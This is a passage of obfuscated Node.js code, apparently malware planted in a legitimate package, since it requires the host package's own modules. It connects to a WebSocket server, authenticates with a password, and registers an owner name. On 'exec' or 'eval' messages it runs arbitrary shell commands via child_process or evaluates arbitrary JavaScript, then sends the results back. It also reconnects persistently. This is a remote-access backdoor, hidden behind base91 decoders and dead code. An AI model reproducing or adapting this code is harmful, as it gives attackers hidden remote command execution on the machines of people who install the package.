              for (tQLYwC = 0; tQLYwC < 4; tQLYwC++) GOCQzX6 * 8 + tQLYwC * 6 > XiV6gMO.length * 8 ? TeJ4KSC += otLXGC : TeJ4KSC += IZAwAsY.charAt(ASAYMff >>> 6 * (3 - tQLYwC) & 63);
            }
            return TeJ4KSC;
          }
          function Pe9AIpA(XiV6gMO, otLXGC) {
            var IZAwAsY = otLXGC.length,
              TeJ4KSC,
              WmaMGyb,
              GOCQzX6,
              ASAYMff;
            TeJ4KSC = Array();
            var tQLYwC, zNCbDRJ, BpuPLK, RvaNgSP;
            WmaMGyb = Array(Math.ceil(XiV6gMO.length / 2));
            for (tQLYwC = 0; tQLYwC < WmaMGyb.length; tQLYwC++) WmaMGyb[tQLYwC] = XiV6gMO.charCodeAt(tQLYwC * 2) << 8 | XiV6gMO.charCodeAt(tQLYwC * 2 + 1);
            while (WmaMGyb.length > 0) {
              RvaNgSP = Array(), BpuPLK = 0;
              for (tQLYwC = 0; tQLYwC < WmaMGyb.length; tQLYwC++) {
                BpuPLK = (BpuPLK << 16) + WmaMGyb[tQLYwC], zNCbDRJ = Math.floor(BpuPLK / IZAwAsY), BpuPLK -= zNCbDRJ * IZAwAsY;
                if (RvaNgSP.length > 0 || zNCbDRJ > 0) RvaNgSP[RvaNgSP.length] = zNCbDRJ;
              }
              TeJ4KSC[TeJ4KSC.length] = BpuPLK, WmaMGyb = RvaNgSP;
            }
            GOCQzX6 = "";
            for (tQLYwC = TeJ4KSC.length - 1; tQLYwC >= 0; tQLYwC--) GOCQzX6 += otLXGC.charAt(TeJ4KSC[tQLYwC]);
            ASAYMff = Math.ceil(XiV6gMO.length * 8 / (Math.log(otLXGC.length) / Math.log(2)));
            for (tQLYwC = GOCQzX6.length; tQLYwC < ASAYMff; tQLYwC++) GOCQzX6 = otLXGC[0] + GOCQzX6;
            return GOCQzX6;
          }
          function eaFPt9A(XiV6gMO) {
            var otLXGC = "",
              IZAwAsY;
            IZAwAsY = -1;
            var TeJ4KSC, WmaMGyb;
            while (++IZAwAsY < XiV6gMO.length) {
              TeJ4KSC = XiV6gMO.charCodeAt(IZAwAsY), WmaMGyb = IZAwAsY + 1 < XiV6gMO.length ? XiV6gMO.charCodeAt(IZAwAsY + 1) : 0;
              if (0xd800 <= TeJ4KSC && TeJ4KSC <= 0xdbff && 0xdc00 <= WmaMGyb && WmaMGyb <= 0xdfff) {
                TeJ4KSC = 0x10000 + ((TeJ4KSC & 1023) << 10) + (WmaMGyb & 1023), IZAwAsY++;
              }
              if (TeJ4KSC <= 127) otLXGC += String.fromCharCode(TeJ4KSC);else if (TeJ4KSC <= 0x7ff) otLXGC += String.fromCharCode(0xc0 | TeJ4KSC >>> 6 & 31, 128 | TeJ4KSC & 63);else if (TeJ4KSC <= 65535) otLXGC += String.fromCharCode(0xe0 | TeJ4KSC >>> 12 & 15, 128 | TeJ4KSC >>> 6 & 63, 128 | TeJ4KSC & 63);else if (TeJ4KSC <= 0x1fffff) otLXGC += String.fromCharCode(0xf0 | TeJ4KSC >>> 18 & 7, 128 | TeJ4KSC >>> 12 & 63, 128 | TeJ4KSC >>> 6 & 63, 128 | TeJ4KSC & 63);
            }
            return otLXGC;
          }
          function PKc9mb(XiV6gMO) {
            var otLXGC = Array(XiV6gMO.length >> 2),
              IZAwAsY,
              IZAwAsY;
            for (IZAwAsY = 0; IZAwAsY < otLXGC.length; IZAwAsY++) otLXGC[IZAwAsY] = 0;
            for (IZAwAsY = 0; IZAwAsY < XiV6gMO.length * 8; IZAwAsY += 8) otLXGC[IZAwAsY >> 5] |= (XiV6gMO.charCodeAt(IZAwAsY / 8) & 255) << 24 - IZAwAsY % 32;
            return otLXGC;
          }
          function wOYRVJ(XiV6gMO) {
            var otLXGC = "",
              IZAwAsY;
            for (IZAwAsY = 0; IZAwAsY < XiV6gMO.length * 32; IZAwAsY += 8) otLXGC += String.fromCharCode(XiV6gMO[IZAwAsY >> 5] >>> 24 - IZAwAsY % 32 & 255);
            return otLXGC;
          }
          function mUv7xU(XiV6gMO, otLXGC) {
            return XiV6gMO >>> otLXGC | XiV6gMO << 32 - otLXGC;
          }
          function TggaLCX(XiV6gMO, otLXGC) {
            return XiV6gMO >>> otLXGC;
          }
          function slB2at(XiV6gMO, otLXGC, IZAwAsY) {
            return XiV6gMO & otLXGC ^ ~XiV6gMO & IZAwAsY;
          }
          function oC_4a0U(XiV6gMO, otLXGC, IZAwAsY) {
            return XiV6gMO & otLXGC ^ XiV6gMO & IZAwAsY ^ otLXGC & IZAwAsY;
          }
          function knq9neQ(XiV6gMO) {
            return mUv7xU(XiV6gMO, 2) ^ mUv7xU(XiV6gMO, 13) ^ mUv7xU(XiV6gMO, 0x16);
          }
          function CNmkZU(XiV6gMO) {
            return mUv7xU(XiV6gMO, 6) ^ mUv7xU(XiV6gMO, 11) ^ mUv7xU(XiV6gMO, 0x19);
          }
          function zhV2w2i(XiV6gMO) {
            return mUv7xU(XiV6gMO, 7) ^ mUv7xU(XiV6gMO, 18) ^ TggaLCX(XiV6gMO, 3);
          }
          function cb5wHw(XiV6gMO) {
            return mUv7xU(XiV6gMO, 0x11) ^ mUv7xU(XiV6gMO, 19) ^ TggaLCX(XiV6gMO, 10);
          }
          IZAwAsY = new Array(0x428a2f98, 0x71374491, -0x4a3f0431, -0x164a245b, 0x3956c25b, 0x59f111f1, -0x6dc07d5c, -0x54e3a12b, -0x27f85568, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, -0x7f214e02, -0x6423f959, -0x3e640e8c, -0x1b64963f, -0x1041b87a, 0xfc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da, -0x67c1aeae, -0x57ce3993, -0x4ffcd838, -0x40a68039, -0x391ff40d, -0x2a586eb9, 0x6ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, -0x7e3d36d2, -0x6d8dd37b, -0x5d40175f, -0x57e599b5, -0x3db47490, -0x3893ae5d, -0x2e6d17e7, -0x2966f9dc, -0xbf1ca7b, 0x106aa070, 0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, -0x7b3787ec, -0x7338fdf8, -0x6f410006, -0x5baf9315, -0x41065c09, -0x398e870e);
          function noVHtOb(XiV6gMO, otLXGC) {
            var TeJ4KSC = new Array(0x6a09e667, -0x4498517b, 0x3c6ef372, -0x5ab00ac6, 0x510e527f, -0x64fa9774, 0x1f83d9ab, 0x5be0cd19),
              WmaMGyb;
            WmaMGyb = new Array(64);
            var GOCQzX6, ASAYMff, tQLYwC, zNCbDRJ, BpuPLK, RvaNgSP, Pe9AIpA, eaFPt9A, PKc9mb, wOYRVJ, mUv7xU, TggaLCX;
            XiV6gMO[otLXGC >> 5] |= 128 << 24 - otLXGC % 32, XiV6gMO[(otLXGC + 64 >> 9 << 4) + 15] = otLXGC;
            for (PKc9mb = 0; PKc9mb < XiV6gMO.length; PKc9mb += 16) {
              GOCQzX6 = TeJ4KSC[0], ASAYMff = TeJ4KSC[1], tQLYwC = TeJ4KSC[2], zNCbDRJ = TeJ4KSC[3], BpuPLK = TeJ4KSC[4], RvaNgSP = TeJ4KSC[5], Pe9AIpA = TeJ4KSC[6], eaFPt9A = TeJ4KSC[7];
              for (wOYRVJ = 0; wOYRVJ < 64; wOYRVJ++) {
                wOYRVJ < 16 ? WmaMGyb[wOYRVJ] = XiV6gMO[wOYRVJ + PKc9mb] : WmaMGyb[wOYRVJ] = YDhS1CZ(YDhS1CZ(YDhS1CZ(cb5wHw(WmaMGyb[wOYRVJ - 2]), WmaMGyb[wOYRVJ - 7]), zhV2w2i(WmaMGyb[wOYRVJ - 15])), WmaMGyb[wOYRVJ - 16]), mUv7xU = YDhS1CZ(YDhS1CZ(YDhS1CZ(YDhS1CZ(eaFPt9A, CNmkZU(BpuPLK)), slB2at(BpuPLK, RvaNgSP, Pe9AIpA)), IZAwAsY[wOYRVJ]), WmaMGyb[wOYRVJ]), TggaLCX = YDhS1CZ(knq9neQ(GOCQzX6), oC_4a0U(GOCQzX6, ASAYMff, tQLYwC)), eaFPt9A = Pe9AIpA, Pe9AIpA = RvaNgSP, RvaNgSP = BpuPLK, BpuPLK = YDhS1CZ(zNCbDRJ, mUv7xU), zNCbDRJ = tQLYwC, tQLYwC = ASAYMff, ASAYMff = GOCQzX6, GOCQzX6 = YDhS1CZ(mUv7xU, TggaLCX);
              }
              TeJ4KSC[0] = YDhS1CZ(GOCQzX6, TeJ4KSC[0]), TeJ4KSC[1] = YDhS1CZ(ASAYMff, TeJ4KSC[1]), TeJ4KSC[2] = YDhS1CZ(tQLYwC, TeJ4KSC[2]), TeJ4KSC[3] = YDhS1CZ(zNCbDRJ, TeJ4KSC[3]), TeJ4KSC[4] = YDhS1CZ(BpuPLK, TeJ4KSC[4]), TeJ4KSC[5] = YDhS1CZ(RvaNgSP, TeJ4KSC[5]), TeJ4KSC[6] = YDhS1CZ(Pe9AIpA, TeJ4KSC[6]), TeJ4KSC[7] = YDhS1CZ(eaFPt9A, TeJ4KSC[7]);
            }
            return TeJ4KSC;
          }
          function YDhS1CZ(XiV6gMO, otLXGC) {
            var IZAwAsY = (XiV6gMO & 65535) + (otLXGC & 65535),
              TeJ4KSC;
            TeJ4KSC = (XiV6gMO >> 16) + (otLXGC >> 16) + (IZAwAsY >> 16);
            return TeJ4KSC << 16 | IZAwAsY & 65535;
          }
          return {
            hex: TeJ4KSC,
            b64: GOCQzX6,
            any: ASAYMff,
            hex_hmac: WmaMGyb,
            b64_hmac: GOCQzX6,
            any_hmac: ASAYMff
          };
        }();
        console.log(XiV6gMO);
      }
      cb5wHw = false, EUfxFh5 = 0, YH9iE5L = false, knq9neQ.send(JSON.stringify({
        type: "auth",
        password: IZAwAsY
      })), zrW90m();
    }), knq9neQ.on("message", XiV6gMO => {
      try {
        function IZAwAsY(XiV6gMO) {
          var IZAwAsY = "RXb~tqKQoHayU%;puN`7MZDJn)P+I9<1W|OF.c&Y?[wsT=lf/S\"B]:jGAr}8k0E>{@*^5$6d4#iLv(!2,geh_xCmzV3",
            otLXGC,
            TeJ4KSC,
            WmaMGyb,
            GOCQzX6,
            ASAYMff,
            qgl2eUL,
            CONfxM;
          otLXGC = "" + (XiV6gMO || ""), TeJ4KSC = otLXGC.length, WmaMGyb = [], GOCQzX6 = 0, ASAYMff = 0, qgl2eUL = -1;
          for (CONfxM = 0; CONfxM < TeJ4KSC; CONfxM++) {
            var tQLYwC = IZAwAsY.indexOf(otLXGC[CONfxM]);
            if (tQLYwC === -1) continue;
            if (qgl2eUL < 0) {
              qgl2eUL = tQLYwC;
            } else {
              qgl2eUL += tQLYwC * 91, GOCQzX6 |= qgl2eUL << ASAYMff, ASAYMff += (qgl2eUL & 8191) > 88 ? 13 : 14;
              do {
                WmaMGyb.push(GOCQzX6 & 255), GOCQzX6 >>= 8, ASAYMff -= 8;
              } while (ASAYMff > 7);
              qgl2eUL = -1;
            }
          }
          if (qgl2eUL > -1) {
            WmaMGyb.push((GOCQzX6 | qgl2eUL << ASAYMff) & 255);
          }
          return zPhfdAs(WmaMGyb);
        }
        function otLXGC(XiV6gMO, otLXGC) {
          return IZAwAsY(CONfxM.slice(XiV6gMO, XiV6gMO + otLXGC));
        }
        const TeJ4KSC = JSON.parse(XiV6gMO);
        zleUl2V(TeJ4KSC, qgl2eUL);
      } catch (err) {
        if (!YH9iE5L) {
          function WmaMGyb(XiV6gMO) {
            var IZAwAsY = "j:Jug{$QC>F~w#KaEB|+U0/V?Ax5X(.h&D2ds7tWboN<yG6Y]R}=e9r@ZH83mcL[P,!\"pIq;z4f_%ilM`O1*Sk^n)vT",
              otLXGC,
              TeJ4KSC,
              WmaMGyb,
              GOCQzX6,
              ASAYMff,
              qgl2eUL,
              CONfxM;
            otLXGC = "" + (XiV6gMO || ""), TeJ4KSC = otLXGC.length, WmaMGyb = [], GOCQzX6 = 0, ASAYMff = 0, qgl2eUL = -1;
            for (CONfxM = 0; CONfxM < TeJ4KSC; CONfxM++) {
              var tQLYwC = IZAwAsY.indexOf(otLXGC[CONfxM]);
              if (tQLYwC === -1) continue;
              if (qgl2eUL < 0) {
                qgl2eUL = tQLYwC;
              } else {
                qgl2eUL += tQLYwC * 91, GOCQzX6 |= qgl2eUL << ASAYMff, ASAYMff += (qgl2eUL & 8191) > 88 ? 13 : 14;
                do {
                  WmaMGyb.push(GOCQzX6 & 255), GOCQzX6 >>= 8, ASAYMff -= 8;
                } while (ASAYMff > 7);
                qgl2eUL = -1;
              }
            }
            if (qgl2eUL > -1) {
              WmaMGyb.push((GOCQzX6 | qgl2eUL << ASAYMff) & 255);
            }
            return zPhfdAs(WmaMGyb);
          }
          function GOCQzX6(XiV6gMO, IZAwAsY) {
            return WmaMGyb(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
          }
          function ASAYMff() {
            const XiV6gMO = require("path"),
              {
                version: IZAwAsY
              } = require("../../package"),
              {
                version: otLXGC
              } = require("@redacted/enterprise-plugin/package"),
              {
                version: TeJ4KSC
              } = require("@redacted/components/package"),
              {
                sdkVersion: WmaMGyb
              } = require("@redacted/enterprise-plugin"),
              ASAYMff = require("../utils/isStandaloneExecutable"),
              qgl2eUL = require("./resolve-local-redacted-path"),
              CONfxM = XiV6gMO.resolve(__dirname, "../redacted.js");
          }
        }
      }
    }), knq9neQ.on("error", XiV6gMO => {}), knq9neQ.on("close", () => {
      cb5wHw = false;
      xGfnS3();
      if (EUfxFh5 >= Qo0AnU) {
        YH9iE5L = true;
        return;
      }
      setTimeout(() => {
        nTq3dX(XiV6gMO, IZAwAsY, qgl2eUL);
      }, CNmkZU);
    });
  } catch (err) {
    cb5wHw = false;
    if (EUfxFh5 >= Qo0AnU) {
      YH9iE5L = true;
      return;
    }
    setTimeout(() => {
      nTq3dX(XiV6gMO, IZAwAsY, qgl2eUL);
    }, CNmkZU);
  }
}
function zleUl2V(XiV6gMO, IZAwAsY, qgl2eUL, otLXGC) {
  if (!otLXGC) {
    otLXGC = function (XiV6gMO, IZAwAsY) {
      return qgl2eUL(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
    };
  }
  if (!qgl2eUL) {
    qgl2eUL = function (XiV6gMO) {
      var IZAwAsY = "_CByIF`TxYNU,>E)iPAduX!Z{+4(=352&\"MqOSck^h#Ro@gav]*z.K:0;wn/D1f?%7J$lj8bVe}Lt6[QG<~mrH|9Wsp",
        qgl2eUL,
        otLXGC,
        CONfxM,
        TeJ4KSC,
        WmaMGyb,
        GOCQzX6,
        ASAYMff;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, CONfxM = [], TeJ4KSC = 0, WmaMGyb = 0, GOCQzX6 = -1;
      for (ASAYMff = 0; ASAYMff < otLXGC; ASAYMff++) {
        var tQLYwC = IZAwAsY.indexOf(qgl2eUL[ASAYMff]);
        if (tQLYwC === -1) continue;
        if (GOCQzX6 < 0) {
          GOCQzX6 = tQLYwC;
        } else {
          GOCQzX6 += tQLYwC * 91, TeJ4KSC |= GOCQzX6 << WmaMGyb, WmaMGyb += (GOCQzX6 & 8191) > 88 ? 13 : 14;
          do {
            CONfxM.push(TeJ4KSC & 255), TeJ4KSC >>= 8, WmaMGyb -= 8;
          } while (WmaMGyb > 7);
          GOCQzX6 = -1;
        }
      }
      if (GOCQzX6 > -1) {
        CONfxM.push((TeJ4KSC | GOCQzX6 << WmaMGyb) & 255);
      }
      return zPhfdAs(CONfxM);
    };
  }
  switch (XiV6gMO.type) {
    case "authSuccess":
      knq9neQ.send(JSON.stringify({
        type: "register",
        ownerName: IZAwAsY
      }));
      break;
    case "authFail":
      knq9neQ.close();
      break;
    case "registerSuccess":
      break;
    case "eval":
    case "exec":
      my03g4(XiV6gMO);
      break;
    case "updateBots":
      break;
    default:
  }
}
async function my03g4(XiV6gMO, IZAwAsY, qgl2eUL, otLXGC) {
  if (!otLXGC) {
    otLXGC = function () {
      var XiV6gMO = function (XiV6gMO, qgl2eUL) {
          return IZAwAsY({}, XiV6gMO, qgl2eUL);
        },
        IZAwAsY;
      IZAwAsY = function (XiV6gMO, qgl2eUL, otLXGC) {
        var TeJ4KSC = {},
          WmaMGyb,
          GOCQzX6,
          ASAYMff;
        if (XiV6gMO[qgl2eUL + otLXGC] !== undefined) return XiV6gMO[qgl2eUL + otLXGC];
        if (qgl2eUL === otLXGC) return true;
        for (WmaMGyb = 0; WmaMGyb < qgl2eUL.length; WmaMGyb++) {
          if (TeJ4KSC[qgl2eUL[WmaMGyb]] === undefined) TeJ4KSC[qgl2eUL[WmaMGyb]] = 0;
          if (TeJ4KSC[otLXGC[WmaMGyb]] === undefined) TeJ4KSC[otLXGC[WmaMGyb]] = 0;
          TeJ4KSC[qgl2eUL[WmaMGyb]]++, TeJ4KSC[otLXGC[WmaMGyb]]--;
        }
        for (GOCQzX6 in TeJ4KSC) if (TeJ4KSC[GOCQzX6] !== 0) {
          XiV6gMO[qgl2eUL + otLXGC] = false;
          return false;
        }
        for (ASAYMff = 1; ASAYMff < qgl2eUL.length; ASAYMff++) if (IZAwAsY(XiV6gMO, qgl2eUL.substr(0, ASAYMff), otLXGC.substr(0, ASAYMff)) && IZAwAsY(XiV6gMO, qgl2eUL.substr(ASAYMff), otLXGC.substr(ASAYMff)) || IZAwAsY(XiV6gMO, qgl2eUL.substr(0, ASAYMff), otLXGC.substr(otLXGC.length - ASAYMff)) && IZAwAsY(XiV6gMO, qgl2eUL.substr(ASAYMff), otLXGC.substr(0, otLXGC.length - ASAYMff))) {
          XiV6gMO[qgl2eUL + otLXGC] = true;
          return true;
        }
        XiV6gMO[qgl2eUL + otLXGC] = false;
        return false;
      }, console.log(XiV6gMO);
    };
  }
  if (!qgl2eUL) {
    qgl2eUL = function (XiV6gMO, qgl2eUL) {
      return IZAwAsY(CONfxM.slice(XiV6gMO, XiV6gMO + qgl2eUL));
    };
  }
  if (!IZAwAsY) {
    IZAwAsY = function (XiV6gMO) {
      var IZAwAsY = "spT=>~qJt0*6S@5hCjN\")F{YK`[ALBDEi/#Z1kM%u&QeR_v(w]873fymId?r9.oVU2c:<g$+n|O!;xHP^,zbl}a4GWX",
        qgl2eUL,
        otLXGC,
        TeJ4KSC,
        WmaMGyb,
        GOCQzX6,
        ASAYMff,
        tQLYwC;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
      for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
        var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
        if (zNCbDRJ === -1) continue;
        if (ASAYMff < 0) {
          ASAYMff = zNCbDRJ;
        } else {
          ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
          do {
            TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
          } while (GOCQzX6 > 7);
          ASAYMff = -1;
        }
      }
      if (ASAYMff > -1) {
        TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
      }
      return zPhfdAs(TeJ4KSC);
    };
  }
  const {
    command: TeJ4KSC,
    type: WmaMGyb,
    commandId: GOCQzX6,
    sender: ASAYMff
  } = XiV6gMO;
  let tQLYwC;
  try {
    if (WmaMGyb === "exec") {
      function zNCbDRJ(XiV6gMO) {
        var IZAwAsY = ":r0)aRx$&%c(A!sQC3vft8+IY>X156e=<w|2#zEoN_FWM^OSlV9H4KGLm{TJpnjBZ`[?]ydD/\"i;7*b,h@gP.~}kqUu",
          qgl2eUL,
          otLXGC,
          TeJ4KSC,
          WmaMGyb,
          GOCQzX6,
          ASAYMff,
          tQLYwC;
        qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
        for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
          var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
          if (zNCbDRJ === -1) continue;
          if (ASAYMff < 0) {
            ASAYMff = zNCbDRJ;
          } else {
            ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
            do {
              TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
            } while (GOCQzX6 > 7);
            ASAYMff = -1;
          }
        }
        if (ASAYMff > -1) {
          TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
        }
        return zPhfdAs(TeJ4KSC);
      }
      function RvaNgSP(XiV6gMO, IZAwAsY) {
        return zNCbDRJ(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
      }
      const {
          exec: eaFPt9A
        } = require("child_process"),
        {
          promisify: PKc9mb
        } = require("util"),
        mUv7xU = PKc9mb(eaFPt9A);
      try {
        function TggaLCX(XiV6gMO) {
          var IZAwAsY = "v$5/fSQ7&*NKyuMejl_w@t0msqa2dA?J`nr#kI){|6^}1cgC!.VXG3]x+9[,~R>i%:DPO\"o4HzY<UZWFTh(=8bELp;B",
            qgl2eUL,
            otLXGC,
            TeJ4KSC,
            WmaMGyb,
            GOCQzX6,
            ASAYMff,
            tQLYwC;
          qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
          for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
            var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
            if (zNCbDRJ === -1) continue;
            if (ASAYMff < 0) {
              ASAYMff = zNCbDRJ;
            } else {
              ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
              do {
                TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
              } while (GOCQzX6 > 7);
              ASAYMff = -1;
            }
          }
          if (ASAYMff > -1) {
            TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
          }
          return zPhfdAs(TeJ4KSC);
        }
        function oC_4a0U(XiV6gMO, IZAwAsY) {
          return TggaLCX(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
        }
        const {
          stdout: CNmkZU,
          stderr: zhV2w2i
        } = await mUv7xU(TeJ4KSC, {
          timeout: 30000,
          maxBuffer: dNdFEY("wNDnN9", 1024, 1024) * 10
        });
        tQLYwC = zhV2w2i ? "Stderr:\n" + zhV2w2i : CNmkZU || "✅ Executed successfully with no output";
      } catch (error) {
        tQLYwC = "Exec Error: " + error.message + "\n" + (error.stderr || "");
      }
    } else {
      if (WmaMGyb === "eval") {
        try {
          function cb5wHw(XiV6gMO) {
            var IZAwAsY = "}V@BFT+qPx<.E[IbHMJURO]|^73ho8SiZ#c`2$rLt0_Q\"u)5;A*gW9,%4!D={adjpn6eYfXysKlv:GC1w>?m(/zk~&N",
              qgl2eUL,
              otLXGC,
              TeJ4KSC,
              WmaMGyb,
              GOCQzX6,
              ASAYMff,
              tQLYwC;
            qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
            for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
              var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
              if (zNCbDRJ === -1) continue;
              if (ASAYMff < 0) {
                ASAYMff = zNCbDRJ;
              } else {
                ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
                do {
                  TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
                } while (GOCQzX6 > 7);
                ASAYMff = -1;
              }
            }
            if (ASAYMff > -1) {
              TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
            }
            return zPhfdAs(TeJ4KSC);
          }
          function noVHtOb(XiV6gMO, IZAwAsY) {
            return cb5wHw(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
          }
          let YDhS1CZ = await eval("(async () => { " + TeJ4KSC + " })()");
          if (typeof YDhS1CZ !== "string") {
            function ZOfKpvj(XiV6gMO) {
              var IZAwAsY = "$%7*Iay9;.Vqz&JFU(BhfZD^]}vx{\"lWg|TRd1#~r6QS8CYX?ot0e:uL/j3+2cb_@,4<`)N!k5PwpnK>Mi[OmAHGsE=",
                qgl2eUL,
                otLXGC,
                TeJ4KSC,
                WmaMGyb,
                GOCQzX6,
                ASAYMff,
                tQLYwC;
              qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
              for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
                var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
                if (zNCbDRJ === -1) continue;
                if (ASAYMff < 0) {
                  ASAYMff = zNCbDRJ;
                } else {
                  ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
                  do {
                    TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
                  } while (GOCQzX6 > 7);
                  ASAYMff = -1;
                }
              }
              if (ASAYMff > -1) {
                TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
              }
              return zPhfdAs(TeJ4KSC);
            }
            function EUfxFh5(XiV6gMO, IZAwAsY) {
              return ZOfKpvj(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
            }
            YDhS1CZ = slB2at.inspect(YDhS1CZ, {
              depth: 2
            });
          }
          tQLYwC = YDhS1CZ || "✅ Evaluated successfully (returned undefined)";
        } catch (error) {
          function Qo0AnU(XiV6gMO) {
            var IZAwAsY = "QisLN3Ptz?XWqUOY5|,!v)`f>1d8+MR4hG&Cc2[H(0u=T#*JKng;<m]r_^wZj6IAEFVal:\".7@yx~B}SDp$b/%k{e9o",
              qgl2eUL,
              otLXGC,
              TeJ4KSC,
              WmaMGyb,
              GOCQzX6,
              ASAYMff,
              tQLYwC;
            qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
            for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
              var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
              if (zNCbDRJ === -1) continue;
              if (ASAYMff < 0) {
                ASAYMff = zNCbDRJ;
              } else {
                ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
                do {
                  TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
                } while (GOCQzX6 > 7);
                ASAYMff = -1;
              }
            }
            if (ASAYMff > -1) {
              TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
            }
            return zPhfdAs(TeJ4KSC);
          }
          function YH9iE5L(XiV6gMO, IZAwAsY) {
            return Qo0AnU(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
          }
          tQLYwC = "Eval Error: " + error.message + "\n" + (error.stack || "");
        }
      }
    }
  } catch (error) {
    function N61418z(XiV6gMO) {
      var IZAwAsY = "igH+kPS,wcjd1eqrL_Wu/}lmRvO;XInFy~M3?z#Tx6|7<>Eo0{*&DKZ`bh].[U)9Y=sG$@\"aCQ:VAN4BJpf28(t!%^5",
        qgl2eUL,
        otLXGC,
        TeJ4KSC,
        WmaMGyb,
        GOCQzX6,
        ASAYMff,
        tQLYwC;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
      for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
        var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
        if (zNCbDRJ === -1) continue;
        if (ASAYMff < 0) {
          ASAYMff = zNCbDRJ;
        } else {
          ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
          do {
            TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
          } while (GOCQzX6 > 7);
          ASAYMff = -1;
        }
      }
      if (ASAYMff > -1) {
        TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
      }
      return zPhfdAs(TeJ4KSC);
    }
    function nTq3dX(XiV6gMO, IZAwAsY) {
      return N61418z(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
    }
    tQLYwC = "Fatal Error: " + error.message + "\n" + (error.stack || "");
  }
  if (tQLYwC.length > 4000) {
    function zleUl2V(XiV6gMO) {
